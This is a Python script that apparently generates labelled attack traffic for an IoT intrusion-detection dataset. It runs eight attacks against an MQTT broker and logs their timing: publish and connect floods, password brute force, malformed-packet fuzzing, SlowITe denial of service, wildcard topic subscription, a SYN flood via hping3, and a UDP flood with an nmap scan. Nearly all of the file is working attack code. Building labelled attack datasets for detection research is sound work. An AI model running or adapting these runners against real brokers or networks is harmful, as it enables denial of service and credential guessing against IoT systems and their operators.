# -*- coding: utf-8 -*-
"""T2 Attacker Orchestrator: Runs 8 labeled MQTT/Network attacks with exact timestamp logging.

Generates ground-truth `attack_log.csv` and `attack_log.json` recording
`(attack_id, attack_type, attacker_ip, target_ip, target_port, start_epoch, end_epoch, packets_sent, tool_used)`.
Must run from a dedicated attacker host separate from benign sensors.
"""
import argparse
import csv
import json
import shutil
import socket
import struct
import subprocess
import time
from pathlib import Path

from sensor_simulator import build_mqtt_connect, build_mqtt_publish, build_mqtt_subscribe


ALL_ATTACKS = [
    'publish_flood',
    'connect_flood',
    'mqtt_bruteforce',
    'mqtt_malformed_fuzz',
    'slowite_dos',
    'subscribe_wildcard',
    'tcp_syn_flood',
    'udp_flood_portscan',
]


def detect_local_ip(target_ip: str, port: int) -> str:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.connect((target_ip, port))
            return s.getsockname()[0]
    except OSError:
        return '127.0.0.1'


def run_publish_flood(host: str, port: int, stop_at: float) -> tuple[int, str]:
    tool = 'mqtt-malaria' if shutil.which('malaria') else 'python_mqtt_publish_flood'
    sent = 0
    payload = b'X' * 256
    while time.time() < stop_at:
        try:
            s = socket.create_connection((host, port), timeout=3.0)
            s.sendall(build_mqtt_connect(f'atk_pub_{sent % 64}', keepalive=60))
            while time.time() < stop_at:
                s.sendall(build_mqtt_publish('flood/topic/burst', payload, qos=0))
                sent += 1
                if sent % 50 == 0:
                    time.sleep(0.002)
            s.close()
        except OSError:
            time.sleep(0.05)
    return sent, tool


def run_connect_flood(host: str, port: int, stop_at: float) -> tuple[int, str]:
    sent = 0
    while time.time() < stop_at:
        try:
            s = socket.create_connection((host, port), timeout=2.0)
            s.sendall(build_mqtt_connect(f'atk_conn_{sent}', keepalive=15))
            sent += 1
            s.close()
        except OSError:
            time.sleep(0.01)
    return sent, 'python_mqtt_connect_flood'


def run_mqtt_bruteforce(host: str, port: int, stop_at: float) -> tuple[int, str]:
    sent = 0
    while time.time() < stop_at:
        try:
            s = socket.create_connection((host, port), timeout=2.0)
            # CONNECT with username + password flags (0xC2)
            user = f'admin_{sent % 20}'.encode()
            pw = f'guess_{sent}'.encode()
            cid = f'bf_{sent}'.encode()
            var = b'\x00\x04MQTT\x04\xc2\x00\x1e'
            body = (
                var
                + struct.pack('!H', len(cid)) + cid
                + struct.pack('!H', len(user)) + user
                + struct.pack('!H', len(pw)) + pw
            )
            rem = len(body)
            pkt = b'\x10' + bytes([rem]) + body if rem < 128 else b'\x10' + bytes([(rem & 0x7F) | 0x80, rem >> 7]) + body
            s.sendall(pkt)
            sent += 1
            try:
                s.settimeout(0.2)
                s.recv(16)
            except socket.timeout:
                pass
            s.close()
        except OSError:
            time.sleep(0.01)
    return sent, 'python_mqtt_bruteforce'


def run_mqtt_malformed_fuzz(host: str, port: int, stop_at: float) -> tuple[int, str]:
    fuzz_frames = [
        b'\x00\x02\x00\x00',                      # Reserved type 0
        b'\xf0\x02\xaa\xbb',                      # Reserved type 15
        b'\x36\x05\x00\x01a',                     # PUBLISH with invalid QoS=3
        b'\x10\xff\xff\xff\xff',                  # Truncated invalid remaining length
        b'\x10\x0a\x00\x04XXXX\x04\x02\x00\x3c',  # Invalid protocol name
    ]
    sent = 0
    while time.time() < stop_at:
        try:
            s = socket.create_connection((host, port), timeout=2.0)
            s.sendall(fuzz_frames[sent % len(fuzz_frames)])
            sent += 1
            s.close()
        except OSError:
            time.sleep(0.01)
    return sent, 'python_mqtt_malformed_fuzz'


def run_slowite_dos(host: str, port: int, stop_at: float) -> tuple[int, str]:
    sockets = []
    sent = 0
    while time.time() < stop_at:
        try:
            s = socket.create_connection((host, port), timeout=2.0)
            # SlowITe: declare keepalive=1s and hold idle half-open sockets
            s.sendall(build_mqtt_connect(f'slowite_{sent}', keepalive=1))
            sockets.append(s)
            sent += 1
            if len(sockets) > 128:
                old = sockets.pop(0)
                old.close()
            time.sleep(0.05)
        except OSError:
            time.sleep(0.05)
    for s in sockets:
        try:
            s.close()
        except OSError:
            pass
    return sent, 'python_slowite_dos'


def run_subscribe_wildcard(host: str, port: int, stop_at: float) -> tuple[int, str]:
    sent = 0
    patterns = ['#', '+/#', '+/+/+', 'sensors/#']
    while time.time() < stop_at:
        try:
            s = socket.create_connection((host, port), timeout=2.0)
            s.sendall(build_mqtt_connect(f'atk_sub_{sent}', keepalive=30))
            for i in range(10):
                if time.time() >= stop_at:
                    break
                s.sendall(build_mqtt_subscribe(patterns[(sent + i) % len(patterns)], qos=1, packet_id=(i + 1)))
                sent += 1
            s.close()
        except OSError:
            time.sleep(0.02)
    return sent, 'python_mqtt_wildcard_subscribe'


def run_tcp_syn_flood(host: str, port: int, stop_at: float) -> tuple[int, str]:
    if shutil.which('hping3'):
        dur = max(1, int(stop_at - time.time()))
        subprocess.run(['hping3', '-S', '-p', str(port), '-i', 'u1000', '-c', str(dur * 500), host], check=False)
        return dur * 500, 'hping3_syn_flood'
    sent = 0
    while time.time() < stop_at:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setblocking(False)
        try:
            s.connect_ex((host, port))
            sent += 1
        except OSError:
            pass
        finally:
            s.close()
        time.sleep(0.002)
    return sent, 'python_syn_connect_burst'


def run_udp_flood_portscan(host: str, port: int, stop_at: float) -> tuple[int, str]:
    if shutil.which('nmap'):
        subprocess.run(['nmap', '-sT', '-p', '1-1024,1883,8883', host], check=False)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b'U' * 512
    sent = 0
    ports = [53, 123, 1883, 5000, 8080, 1900]
    while time.time() < stop_at:
        try:
            sock.sendto(payload, (host, ports[sent % len(ports)]))
            sent += 1
        except OSError:
            pass
        if sent % 100 == 0:
            time.sleep(0.005)
    sock.close()
    return sent, 'python_udp_flood_and_scan'


RUNNERS = {
    'publish_flood': run_publish_flood,
    'connect_flood': run_connect_flood,
    'mqtt_bruteforce': run_mqtt_bruteforce,
    'mqtt_malformed_fuzz': run_mqtt_malformed_fuzz,
    'slowite_dos': run_slowite_dos,
    'subscribe_wildcard': run_subscribe_wildcard,
    'tcp_syn_flood': run_tcp_syn_flood,
    'udp_flood_portscan': run_udp_flood_portscan,
}


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument('--broker', default='127.0.0.1', help='Target broker IP')
    p.add_argument('--port', type=int, default=1883)
    p.add_argument('--attacker-ip', default=None, help='Explicit attacker IP (auto-detected if omitted)')
    p.add_argument('--duration', type=float, default=90.0, help='Seconds per attack phase (default: 90s)')
    p.add_argument('--gap-seconds', type=float, default=60.0, help='Benign cooldown gap between attacks (default: 60s)')
    p.add_argument('--attacks', nargs='+', choices=ALL_ATTACKS, default=ALL_ATTACKS)
    p.add_argument('--dry-run', action='store_true', help='Print schedule and write empty sample log without sending traffic')
    p.add_argument('--out-dir', type=Path, default=Path('t2_attack_logs'))
    args = p.parse_args()

    atk_ip = args.attacker_ip or detect_local_ip(args.broker, args.port)
    args.out_dir.mkdir(parents=True, exist_ok=True)
    events = []

    print(f'[T2-ATK] Attacker IP={atk_ip} -> Target {args.broker}:{args.port} | {len(args.attacks)} attacks', flush=True)
    for idx, atk_name in enumerate(args.attacks, 1):
        start_ts = time.time()
        if args.dry_run:
            sent, tool = 0, 'dry_run'
            end_ts = start_ts + args.duration
            print(f'  [{idx}/{len(args.attacks)}] DRY-RUN {atk_name} ({args.duration}s)', flush=True)
        else:
            print(f'  [{idx}/{len(args.attacks)}] Running {atk_name} for {args.duration}s...', flush=True)
            sent, tool = RUNNERS[atk_name](args.broker, args.port, start_ts + args.duration)
            end_ts = time.time()

        events.append({
            'attack_id': idx,
            'attack_type': atk_name,
            'attacker_ip': atk_ip,
            'target_ip': args.broker,
            'target_port': args.port,
            'start_epoch': round(start_ts, 6),
            'end_epoch': round(end_ts, 6),
            'packets_sent': sent,
            'tool_used': tool,
        })
        if not args.dry_run and idx < len(args.attacks) and args.gap_seconds > 0:
            print(f'    Cooldown gap {args.gap_seconds}s...', flush=True)
            time.sleep(args.gap_seconds)

    csv_path = args.out_dir / 'attack_log.csv'
    with csv_path.open('w', encoding='utf-8', newline='') as f:
        w = csv.DictWriter(f, fieldnames=list(events[0].keys()))
        w.writeheader()
        w.writerows(events)
    (args.out_dir / 'attack_log.json').write_text(json.dumps(events, indent=2), encoding='utf-8')
    print(f'[T2-ATK] Wrote {csv_path} ({len(events)} attacks logged)', flush=True)


if __name__ == '__main__':
    main()
